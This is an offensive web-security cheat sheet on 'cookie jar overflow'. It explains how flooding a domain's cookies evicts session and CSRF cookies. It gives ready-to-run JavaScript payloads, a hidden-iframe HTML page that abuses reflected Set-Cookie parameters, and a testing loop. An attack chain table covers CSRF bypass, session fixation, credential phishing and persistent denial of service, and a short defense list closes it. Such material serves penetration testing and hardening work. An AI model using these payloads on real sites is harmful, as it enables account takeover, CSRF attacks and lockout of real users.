# Cookie Jar Overflow — Evicting Session and CSRF Cookies via Browser Storage Limits

Browser per-domain cookie limits exploited to evict victim's existing cookies. Attacker sets many cookies from controlled subdomain or via reflected cookie param → forces browser to discard session cookies, CSRF tokens → session destruction, CSRF bypass, forced re-auth, or persistent DoS.

## Browser Cookie Limits

| Browser | Max Cookies/Domain | Max Size/Cookie | Total Storage |
|---------|-------------------|-----------------|---------------|
| Chrome | ~180 | ~4096 bytes | ~80 KB/domain |
| Firefox | ~150 | ~4097 bytes | ~80 KB/domain |
| Safari | ~50–600 (varies) | ~4096 bytes | Varies |

Eviction = LRU or least-recently-created.

## Attack Patterns

### Session Cookie Eviction

```javascript
for (let i = 0; i < 200; i++) {
    document.cookie = `overflow_${i}=${'A'.repeat(4000)}; Domain=.example.com; Path=/`;
}
// Session cookie evicted → next request unauthenticated
```

### CSRF Token Eviction

```javascript
// Step 1: Evict all existing cookies
for (let i = 0; i < 200; i++) {
    document.cookie = `evict_${i}=${'B'.repeat(4000)}; Domain=.example.com; Path=/`;
}

// Step 2: Clean up overflow cookies
for (let i = 0; i < 200; i++) {
    document.cookie = `evict_${i}=; expires=Thu, 01 Jan 1970 00:00:00 GMT; Domain=.example.com; Path=/`;
}
// Cookie jar now empty — no CSRF cookie → server may skip validation
```

### Forced Re-authentication + Session Fixation

1. Evict session cookie via overflow
2. App redirects to login
3. Pre-set known session cookie after eviction → victim authenticates into attacker's session

## Via Reflected Cookie Parameters

If server mirrors query param into `Set-Cookie`, no subdomain control needed:

```html
<script>
for (let i = 0; i < 50; i++) {
    let iframe = document.createElement('iframe');
    iframe.style.display = 'none';
    iframe.src = `https://target.example.com/?trackingparam_${i}=${'C'.repeat(4000)}`;
    document.body.appendChild(iframe);
}
setTimeout(() => { window.location = 'https://target.example.com/'; }, 5000);
</script>
```

## Testing

1. Count existing cookies — Browser DevTools (Application > Cookies)
2. Set cookies incrementally, observe when existing cookies disappear
3. Verify session impact — evict session cookie, confirm app treats as unauthenticated
4. Test CSRF bypass — evict CSRF cookie, attempt cross-site state-changing request

```javascript
let evicted = false;
for (let i = 0; i < 200 && !evicted; i++) {
    document.cookie = `test_${i}=${'X'.repeat(4000)}; Domain=.example.com; Path=/`;
    if (!document.cookie.includes('session_id=')) {
        console.log(`Session cookie evicted after ${i + 1} cookies`);
        evicted = true;
    }
}
```

## Chain Table

| Chain | Impact |
|-------|--------|
| Cookie overflow → CSRF token eviction → CSRF | Full CSRF bypass if server skips validation when cookie absent |
| Cookie overflow → session eviction → session fixation | ATO if attacker pre-sets known session after eviction |
| Cookie overflow → forced re-auth → open redirect | Credential phishing |
| Cookie overflow → persistent DoS | Victim locked out if overflow cookies trigger 400 errors |

## Key Takeaways

- Hard per-domain browser limits → exceeding evicts security-critical cookies
- Doesn't require XSS if reflected cookie param exists — any endpoint mirroring input into `Set-Cookie` sufficient
- Deliverable cross-site via iframes, image tags, or redirect chains
- Double-submit CSRF: if CSRF cookie evicted + server skips validation when absent → fully bypassed
- Defense: `__Host-` prefixed cookies, server-side session storage, always reject requests missing expected CSRF cookies
